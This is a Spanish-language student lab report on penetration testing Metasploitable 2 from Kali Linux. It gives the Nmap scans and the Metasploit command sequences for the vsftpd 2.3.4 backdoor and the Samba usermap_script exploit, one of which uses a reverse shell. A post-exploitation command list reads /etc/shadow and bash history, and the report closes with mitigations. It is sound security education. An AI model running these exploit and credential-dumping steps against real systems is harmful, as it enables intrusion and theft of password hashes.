Laboratorio de Ethical Hacking con Kali Linux y Metasploitable 2
Asignatura: Seguridad de la Información
Programa: Ingeniería de Software
Fundación Universitaria Compensar

1. Introducción
El ethical hacking consiste en usar las mismas técnicas que un atacante pero con autorización, con el objetivo de encontrar vulnerabilidades antes de que las encuentren los malos. En este laboratorio se montó un entorno aislado con dos máquinas virtuales: Kali Linux como atacante y Metasploitable 2 como víctima.
Una prueba de penetración tiene cuatro fases: reconocimiento, escaneo, explotación y post-explotación. La idea es ir recolectando información que sirva para la fase siguiente. En esta práctica se siguió ese flujo completo, terminando con acceso root a la máquina víctima.
Las herramientas principales fueron Nmap para el escaneo y Metasploit Framework para la explotación. Ambas son estándar de la industria y vienen preinstaladas en Kali. Metasploitable 2 es una distribución vulnerable hecha por Rapid7 específicamente para entrenamiento, así que tiene varios servicios desactualizados a propósito.
2. Objetivos
Objetivo general: comprender el proceso de identificación y explotación de vulnerabilidades en un entorno controlado, analizando los riesgos y proponiendo mitigaciones.
Objetivos específicos:

Configurar un laboratorio aislado en VMware con Kali Linux y Metasploitable 2.
Hacer reconocimiento de red con Nmap para identificar servicios vulnerables.
Explotar al menos dos vulnerabilidades reales con Metasploit y obtener acceso root.
Documentar la post-explotación recolectando información del sistema comprometido.

3. Procedimiento
Parte A: Configuración del entorno
Se configuró una red Host-only en VMware (VMnet1, subred 192.168.56.0/24) para aislar las máquinas. Esto es importante porque Metasploitable 2 es muy vulnerable y exponerla a la red real sería peligroso.
MáquinaIPUsuarioKali Linux192.168.56.101kaliMetasploitable 2192.168.56.102msfadmin
Se verificaron las IPs en ambas máquinas y se probó la conectividad con ping.
bash# En Kali
ip a

# En Metasploitable
ifconfig eth0

# Desde Kali hacia Metasploitable
ping -c 4 192.168.56.102
Evidencias: 01_ip_kali.png, 02_ip_metasploitable.png, 03_ping_conectividad.png
Parte B: Reconocimiento y escaneo
Primero se hizo un descubrimiento de hosts para confirmar que Metasploitable estaba viva en la red:
bashsudo nmap -sn 192.168.56.0/24
Después se hizo el escaneo completo de puertos y servicios:
bashsudo nmap -sV -sC -p- -T4 -oN nmap_scan_metasploitable2.txt 192.168.56.102
Los flags significan: -sV detecta versiones, -sC corre scripts NSE básicos, -p- escanea los 65535 puertos, -T4 usa temporización rápida y -oN guarda el resultado en archivo.
Evidencias: 04_nmap_descubrimiento.png, 05 a 07 nmap_escaneo, 08_nmap_archivo_guardado.png
Servicios encontrados que importan:
PuertoServicioVersiónNotas21FTPvsftpd 2.3.4Tiene backdoor conocido22SSHOpenSSH 4.7p1Versión vieja23TelnetabiertoTexto plano, inseguro80HTTPApache 2.2.8Obsoleto139, 445Samba3.0.20-DebianVulnerable a usermap_script1524bindshellroot shellLiteralmente una shell root abierta3306MySQL5.0.51aAccesible desde la red8180Tomcat5.5Versión obsoleta
Se eligieron VSFTPD y Samba para explotación porque son las que pide el PDF y son ataques clásicos.
Parte C: Explotación
C.1 VSFTPD 2.3.4 Backdoor
En 2011 alguien comprometió el servidor oficial de descargas de vsftpd y subió una versión con puerta trasera. Cuando alguien intenta loguearse con un usuario que termine en :), el servicio abre el puerto 6200 con una shell root sin pedir contraseña.
Pasos:
msfconsole
search vsftpd 2.3.4
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.102
exploit
Una vez dentro:
whoami       # root
id           # uid=0(root)
Evidencias: 09_msfconsole_inicio.png, 10_search_vsftpd.png, 11_use_exploit_options.png, 12_set_rhosts.png, 13_exploit_vsftpd_exitoso.png, 14_evidencia_root_shadow.png
C.2 Samba usermap_script (CVE-2007-2447)
Samba 3.0.20 tiene una falla en el parámetro username map script: pasa el nombre de usuario directamente a un script del sistema sin sanitizar. Si en vez de un nombre normal se manda código entre acentos graves, eso se ejecuta como root porque smbd corre como root.
Pasos:
sessions -K
use exploit/multi/samba/usermap_script
set RHOSTS 192.168.56.102
set LHOST 192.168.56.101
set LPORT 4444
exploit
A diferencia del exploit anterior que usa bind shell, este usa reverse shell. Es decir, la víctima inicia la conexión hacia el atacante en el puerto 4444. Esto funciona mejor cuando hay firewalls porque la conexión sale, no entra.
Evidencias: 15_samba_search.png, 16_samba_use_options.png, 17_samba_set_options.png, 18_samba_exploit_exitoso.png, 19_samba_smbconf.png
Parte D: Post-explotación
Con acceso root se recolectó información del sistema:
bash# Identidad y privilegios
whoami
id
hostname

# Sistema operativo
uname -a
cat /etc/issue
cat /etc/lsb-release

# Red
ifconfig -a
netstat -tulnp

# Usuarios y hashes
cat /etc/passwd
cat /etc/shadow

# Procesos
ps aux

# Archivos sensibles
find / -perm -4000 -type f 2>/dev/null
ls -la /var/www

# Tareas programadas
cat /etc/crontab
cat ~/.bash_history
Evidencias: 20 a 26 (post_whoami, post_sistema_os, post_red_netstat, post_usuarios_shadow, post_procesos, post_suid_archivos, post_crontab_history)
Lo más importante que se obtuvo:

36 usuarios del sistema con sus shells
Hashes MD5 de todas las contraseñas en /etc/shadow (incluyendo root)
Inventario de servicios y procesos activos
Aplicaciones web vulnerables instaladas (DVWA y Mutillidae)
Binarios SUID que podrían usarse para escalar privilegios

4. Resultados

4 hosts activos detectados en la red
Más de 25 puertos abiertos en Metasploitable 2
2 vulnerabilidades críticas explotadas con éxito (acceso root en ambas)
36 usuarios enumerados, hashes de contraseñas extraídos
Múltiples vectores adicionales identificados pero no explotados (Tomcat, MySQL, distccd, etc.)

VulnerabilidadCVEResultadoVSFTPD 2.3.4 BackdoorCVE-2011-2523Acceso rootSamba usermap_scriptCVE-2007-2447Acceso root
5. Análisis
El backdoor de vsftpd es un caso clásico de ataque a la cadena de suministro. No fue un error de programación sino una manipulación intencional del código fuente oficial. Los administradores que descargaron e instalaron esa versión sin verificar las firmas GPG quedaron expuestos. La explotación es trivial: cualquiera con conocimientos básicos de Metasploit puede ejecutarla.
El de Samba es diferente, es un error de programación tradicional. Falta validación de entradas, lo mismo que pasa con SQL injection o XSS pero a nivel de servicio de red. Y como Samba corre como root, cualquier comando inyectado se ejecuta con esos privilegios.
Ambas vulnerabilidades dan ejecución remota de código sin autenticación, con privilegios root. En CVSS las dos son 9.8 (críticas). En un entorno real esto significa compromiso total: lectura de cualquier archivo, modificación de logs para ocultar la presencia, instalación de backdoors persistentes, uso del sistema para atacar otras máquinas en la red.
Mitigaciones para vsftpd:

Actualizar a una versión limpia (2.3.5 o superior)
Verificar firmas GPG de los binarios descargados
No correr el servicio como root
Reemplazar FTP por SFTP (sobre SSH)

Mitigaciones para Samba:

Actualizar a 3.0.25rc3 o posterior
Comentar el username map script si no se necesita
Restringir puertos 139 y 445 con firewall
Segmentar la red

Lo más relevante: ambas vulnerabilidades están parcheadas hace más de una década. Si Metasploitable se hubiera mantenido actualizado, ningún ataque de los que se hicieron habría funcionado. Esto es lo que pasa en la vida real: la mayoría de las brechas de seguridad no son por ataques sofisticados sino por software desactualizado.
Errores que se evitaron:

Si la red hubiera sido Bridged en vez de Host-only, Metasploitable 2 habría quedado expuesta a la red real, lo cual es un riesgo serio.
El escaneo completo (-p-) toma varios minutos, pero si se interrumpe se pueden perder servicios en puertos no estándar como el 1524.

6. Conclusiones
El ethical hacking no es opcional para las empresas modernas. Encontrar vulnerabilidades antes que los atacantes es la única forma de remediarlas a tiempo.
El proceso tiene que ser ordenado. Saltarse el reconocimiento o la enumeración hace que la explotación sea ciega y poco eficiente. Cada fase alimenta a la siguiente.
Mantener los sistemas actualizados es la medida de seguridad más básica y más efectiva. Las dos vulnerabilidades de este lab tienen entre 15 y 19 años. Si el sistema se hubiera actualizado en su momento, no habrían funcionado.
Las herramientas ofensivas son potentes y accesibles. Cualquiera puede descargar Kali Linux y aprender a usar Metasploit en pocas semanas. Las defensas tienen que asumir que el atacante tiene estas capacidades.
La seguridad funciona por capas. Un solo control no alcanza. Hay que combinar parches, segmentación de red, monitoreo, principio de mínimo privilegio y otras medidas. Confiar solo en el firewall o solo en el antivirus es una receta para terminar comprometido.
Practicar en entornos como Metasploitable, HackTheBox o TryHackMe es la forma correcta de aprender. Hacer pentesting sin autorización es delito, sin importar las intenciones.